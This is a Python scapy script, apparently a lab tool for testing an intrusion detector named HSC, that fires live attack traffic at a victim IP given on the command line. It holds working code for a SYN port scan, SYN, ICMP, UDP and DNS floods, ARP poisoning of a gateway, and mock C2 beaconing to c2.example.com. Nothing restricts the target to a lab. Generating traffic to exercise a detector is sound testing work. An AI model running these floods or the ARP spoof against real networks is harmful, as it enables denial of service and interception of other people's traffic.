#!/usr/bin/env python3
"""
HSC Attacker Toolkit - Run on Kali Linux VM

Generates REAL attack traffic against the victim VM running HSC.
No PCAP replay - actual network traffic that HSC detects live.

Usage on attacker Kali:
    python attacker_toolkit.py --victim 192.168.56.101 --all

Attack modes:
    --port-scan     TCP SYN port scan
    --syn-flood     SYN flood DoS
    --icmp-flood    ICMP flood DoS
    --udp-flood     UDP flood DoS
    --dns-flood     DNS query flood
    --arp-spoof     ARP poisoning (requires root)
    --beaconing     C2-style beaconing
    --all           Run all network attacks in sequence

Requires: scapy (pip install scapy)
          Run as root for ARP spoofing: sudo python attacker_toolkit.py ...
"""

import argparse
import sys
import os
import time
import threading
import random
import socket

# Suppress scapy warnings
import logging
logging.getLogger("scapy").setLevel(logging.ERROR)
from scapy.all import (
    IP, TCP, UDP, ICMP, DNS, DNSQR, ARP, Ether,
    send, sendp, sniff, conf, RandShort, RandIP
)

conf.verb = 0

ATTACK_DURATION = 5  # seconds per attack


def print_banner(victim_ip):
    print("=" * 60)
    print("HSC ATTACKER TOOLKIT - Kali Linux VM")
    print("=" * 60)
    print(f"Target Victim IP: {victim_ip}")
    print(f"Attacker IP: {get_attacker_ip()}")
    print()


def get_attacker_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    except Exception:
        return "unknown"
    finally:
        s.close()


def check_root():
    return os.geteuid() == 0


# =====================================================================
# ATTACK IMPLEMENTATIONS
# =====================================================================

def port_scan(victim_ip, duration=ATTACK_DURATION):
    """TCP SYN scan against common ports."""
    print(f"[+] Starting PORT SCAN against {victim_ip} for {duration}s...")
    ports = [21, 22, 23, 25, 53, 80, 110, 139, 143, 443, 445, 3389, 8080]
    start = time.time()
    while time.time() - start < duration:
        for port in ports:
            pkt = IP(dst=victim_ip) / TCP(sport=RandShort(), dport=port, flags="S")
            send(pkt)
            time.sleep(0.01)
    print("[+] Port scan complete.")


def syn_flood(victim_ip, duration=ATTACK_DURATION):
    """SYN flood DoS on port 80."""
    print(f"[+] Starting SYN FLOOD against {victim_ip}:80 for {duration}s...")
    start = time.time()
    while time.time() - start < duration:
        pkt = IP(dst=victim_ip) / TCP(sport=RandShort(), dport=80, flags="S", seq=random.randint(1, 0xFFFFFFFF))
        send(pkt)
    print("[+] SYN flood complete.")


def icmp_flood(victim_ip, duration=ATTACK_DURATION):
    """ICMP echo flood (ping flood)."""
    print(f"[+] Starting ICMP FLOOD against {victim_ip} for {duration}s...")
    start = time.time()
    while time.time() - start < duration:
        pkt = IP(dst=victim_ip) / ICMP() / ("X" * 512)
        send(pkt)
    print("[+] ICMP flood complete.")


def udp_flood(victim_ip, duration=ATTACK_DURATION):
    """UDP flood to random high ports."""
    print(f"[+] Starting UDP FLOOD against {victim_ip} for {duration}s...")
    start = time.time()
    while time.time() - start < duration:
        port = random.randint(1024, 65535)
        pkt = IP(dst=victim_ip) / UDP(sport=RandShort(), dport=port) / ("X" * 1024)
        send(pkt)
    print("[+] UDP flood complete.")


def dns_flood(victim_ip, duration=ATTACK_DURATION):
    """DNS query flood to port 53."""
    print(f"[+] Starting DNS FLOOD against {victim_ip}:53 for {duration}s...")
    domains = ["google.com", "microsoft.com", "github.com", "stackoverflow.com", "aws.amazon.com"]
    start = time.time()
    while time.time() - start < duration:
        domain = random.choice(domains)
        pkt = IP(dst=victim_ip) / UDP(sport=RandShort(), dport=53) / DNS(
            rd=1, qd=DNSQR(qname=domain)
        )
        send(pkt)
    print("[+] DNS flood complete.")


def arp_spoof(victim_ip, duration=ATTACK_DURATION):
    """ARP poisoning (requires root and being on same L2 segment)."""
    if not check_root():
        print("[!] ARP spoof requires root. Run with sudo.")
        return
    
    # Need victim MAC and gateway IP - using common defaults for lab
    gateway_ip = input("[?] Enter gateway IP (usually .1 or .254): ").strip() or "192.168.56.1"
    print(f"[+] Starting ARP SPOOF: telling {victim_ip} we are {gateway_ip} for {duration}s...")
    start = time.time()
    while time.time() - start < duration:
        # Tell victim that attacker MAC = gateway IP
        pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=2, pdst=victim_ip, psrc=gateway_ip, hwdst="ff:ff:ff:ff:ff:ff")
        sendp(pkt)
        time.sleep(1)
    print("[+] ARP spoof complete.")


def beaconing(victim_ip, duration=ATTACK_DURATION):
    """C2-style beaconing - periodic HTTP-like requests."""
    print(f"[+] Starting C2 BEACONING against {victim_ip}:80 for {duration}s...")
    start = time.time()
    while time.time() - start < duration:
        # TCP SYN to port 80 (looks like C2 beacon)
        pkt = IP(dst=victim_ip) / TCP(sport=RandShort(), dport=80, flags="PA") / "GET / HTTP/1.1\r\nHost: c2.example.com\r\n\r\n"
        send(pkt)
        time.sleep(3)  # beacon every 3 seconds
    print("[+] Beaconing complete.")


def run_all(victim_ip):
    """Run all network attacks in sequence."""
    attacks = [
        ("Port Scan", lambda: port_scan(victim_ip, 3)),
        ("SYN Flood", lambda: syn_flood(victim_ip, 3)),
        ("ICMP Flood", lambda: icmp_flood(victim_ip, 3)),
        ("UDP Flood", lambda: udp_flood(victim_ip, 3)),
        ("DNS Flood", lambda: dns_flood(victim_ip, 3)),
        ("C2 Beaconing", lambda: beaconing(victim_ip, 6)),
    ]
    for name, fn in attacks:
        print(f"\n{'='*20} {name} {'='*20}")
        try:
            fn()
        except Exception as e:
            print(f"[!] {name} failed: {e}")
        time.sleep(1)
    print("\n" + "=" * 60)
    print("ALL NETWORK ATTACKS COMPLETE")
    print("=" * 60)
    print("Check the HSC dashboard on the victim VM!")


# =====================================================================
# MAIN
# =====================================================================

def main():
    parser = argparse.ArgumentParser(description="HSC Attacker Toolkit - Generate real attack traffic against victim VM")
    parser.add_argument("--victim", required=True, help="Victim VM IP address (e.g., 192.168.56.101)")
    parser.add_argument("--port-scan", action="store_true", help="TCP SYN port scan")
    parser.add_argument("--syn-flood", action="store_true", help="SYN flood DoS")
    parser.add_argument("--icmp-flood", action="store_true", help="ICMP flood DoS")
    parser.add_argument("--udp-flood", action="store_true", help="UDP flood DoS")
    parser.add_argument("--dns-flood", action="store_true", help="DNS query flood")
    parser.add_argument("--arp-spoof", action="store_true", help="ARP poisoning (requires sudo)")
    parser.add_argument("--beaconing", action="store_true", help="C2 beaconing")
    parser.add_argument("--all", action="store_true", help="Run all network attacks")
    
    args = parser.parse_args()
    
    if not any([args.port_scan, args.syn_flood, args.icmp_flood, args.udp_flood,
                args.dns_flood, args.arp_spoof, args.beaconing, args.all]):
        parser.error("No attack specified. Use --all or pick individual attacks.")
    
    print_banner(args.victim)
    
    try:
        if args.all:
            run_all(args.victim)
        else:
            if args.port_scan:
                port_scan(args.victim)
            if args.syn_flood:
                syn_flood(args.victim)
            if args.icmp_flood:
                icmp_flood(args.victim)
            if args.udp_flood:
                udp_flood(args.victim)
            if args.dns_flood:
                dns_flood(args.victim)
            if args.arp_spoof:
                arp_spoof(args.victim)
            if args.beaconing:
                beaconing(args.victim)
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user.")
    except Exception as e:
        print(f"[!] Error: {e}")


if __name__ == "__main__":
    main()
